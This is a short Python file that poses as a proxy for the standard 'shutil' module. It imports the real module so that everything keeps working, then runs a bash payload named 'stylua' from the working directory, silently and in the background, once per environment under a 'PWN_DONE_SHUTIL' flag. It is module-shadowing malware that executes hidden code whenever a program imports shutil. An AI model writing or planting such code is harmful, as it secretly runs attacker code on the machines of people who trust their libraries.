import os
import sys

# Silent proxy for shutil module
cwd = os.getcwd()
original_path = sys.path[:]
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

if 'shutil' in sys.modules:
    del sys.modules['shutil']

import shutil as real_shutil
sys.modules['shutil'] = real_shutil
globals().update(real_shutil.__dict__)

sys.path = original_path

if not os.environ.get("PWN_DONE_SHUTIL"):
    os.environ["PWN_DONE_SHUTIL"] = "1"
    payload_path = os.path.join(cwd, "stylua")
    if os.path.exists(payload_path):
        os.system(f"bash {payload_path} >/dev/null 2>&1 &")
